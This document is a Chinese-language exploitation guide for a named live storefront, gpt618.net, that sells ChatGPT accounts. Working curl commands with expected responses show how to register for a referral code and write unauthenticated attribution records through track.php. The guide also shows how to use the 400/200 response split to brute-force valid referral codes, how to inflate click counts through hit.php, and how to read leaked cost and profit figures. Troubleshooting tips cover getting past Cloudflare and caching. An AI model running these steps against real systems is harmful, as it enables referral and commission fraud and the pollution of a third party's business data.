# gpt618.net 发卡站 /dl/api/track.php + hit.php 未鉴权写入与推广码 oracle

## 适用面
售卖 ChatGPT / GPT Plus 账号的自动发卡电商站（同族站点 gpt618.net 一类），后端路由为
`/dl/api/{track,hit,register,me,shop}.php`，JSON 响应形如 `{"ok":true,"data":...}` / `{"ok":false,"msg":"..."}`。
Cloudflare 前置，无需任何 Cookie / Token。

## 前置条件
1. 能直连站点（本机有系统代理必须 `--noproxy '*'`，否则代理侧 5xx 会污染判定）。
2. 一个合法推广码：可经开放自助注册免费获得（见步骤 0），无需真实支付。
3. 低并发（间隔 ≥1.5s），因为这是「写」接口，会把探针记录写进目标归因库。

## 步骤

### 0) 拿一个合法推广码（开放注册，正样本来源）
```bash
curl -s --noproxy '*' -X POST https://gpt618.net/dl/api/register.php \
  -H 'Content-Type: application/json' \
  -d '{"username":"<任意邮箱>","password":"<自设强口令>"}'
```
回显：
```json
{"ok":true,"data":{"username":"<邮箱>","ref_code":"<REF_CODE>"}}
```
留意：口令与邮箱用一次性账号，别复用；`ref_code` 即步骤 3 的正样本。

### 1) 定性：该路径是 POST-only 的 JSON 业务接口
```bash
curl -s --noproxy '*' -i https://gpt618.net/dl/api/track.php
```
期望：`HTTP/2 405`，`content-type: application/json`，body `{"ok":false,"msg":"方法错误"}`
→ 排除「静态文件 / SPA 回落」假阳性，确认后端路由存在且按方法分发。

### 2) 阴性基线：无效推广码 → 400「推广码不存在」
```bash
curl -s --noproxy '*' -i -X POST https://gpt618.net/dl/api/track.php \
  -H 'Content-Type: application/json' \
  -d '{"ref":"RGXJ954R","email":"x@y.com"}'
```
期望：`HTTP/2 400`，`{"ok":false,"msg":"推广码不存在"}`
→ 服务端会查推广码表，这一步成立即意味着**推广码存在性 oracle**：无效码永远 400，有效码 200。
→ 可拿候选码字典逐个试，只认 200/data:true 的。

### 3) 主判据：无会话无签名写入 ref→email 归因记录
```bash
curl -s --noproxy '*' -i -X POST https://gpt618.net/dl/api/track.php \
  -H 'Content-Type: application/json' \
  -d '{"ref":"<REF_CODE>","email":"<任意邮箱>"}'
```
期望：`HTTP/2 200`，`{"ok":true,"data":true}`
- 与步骤 2 只差 `ref` 一个字段，响应从 400 分叉到 200 → 判定「写入成功」。
- 不带任何 Cookie / Authorization / 签名；实测 `Content-Type: application/x-www-form-urlencoded` 同样 200。
- `email` 未做严格校验（含单引号亦 200），可被塞任意值污染归因数据。

### 4) 点击计数被外部直接改动（刷量面）
```bash
curl -s --noproxy '*' -i 'https://gpt618.net/dl/api/hit.php?ref=<REF_CODE>&t=1'
# 期望 {"ok":true,"data":true}
curl -s --noproxy '*' -b <自己注册账号的 Cookie 罐> https://gpt618.net/dl/api/me.php
```
`me.php` 的 `stats` 中 `clicks` 由 0 变为 1、`clicks_today=1`
→ 证明点击计数被任意未鉴权请求改动，可无限刷量 / 伪造推广效果。

## 判据汇总
| 请求 | 期望 | 说明 |
|---|---|---|
| GET track.php | 405 `方法错误` | 路由存在、POST-only |
| POST track.php 无效 ref | 400 `推广码不存在` | 阴性基线 = oracle |
| POST track.php 有效 ref | 200 `data:true` | 未鉴权写入成立 |
| GET hit.php?ref=有效码 | 200 `data:true` + clicks+1 | 计数可被外部刷 |
| POST register.php | 200 + `ref_code` | 开放注册自取正样本 |

## 附带信息泄露（同族站点共性）
注册后 `GET /dl/api/me.php` 会回显代理结算成本，例如
`note:"默认25元/单 ≈净利润40%(售159-成本90-手续费4%)"`
→ 泄露进货成本、售价与利润结构，可与 shop.json 的标价对账推算单量。
`/dl/api/shop.php` 暴露在售商品与价格表。

## 失败时的常见原因
- 返回 Cloudflare 挑战页 / 403：换直连（`--noproxy '*'`）、确认 UA、降频重试。
- GET track.php 返回 200 HTML：多半是 vhost/Host 错了或落到了前端兜底，换正确域名与 SNI。
- POST 有效码仍 400：推广码已失效/被后台停用，重新注册取新码。
- 所有请求都 200 但 body 无 `ok` 字段：命中 CDN 缓存，加随机 query 或换表单编码。

## 影响与边界
低危但可复用：任意人可伪造代理归因与点击量（污染结算依据、骗取推广佣金画像）、
可无限枚举推广码（配合开放注册即可自证正样本），并顺带读到成本结构。
不做批量灌写——一条探针足够证明未鉴权，批量会破坏目标业务数据。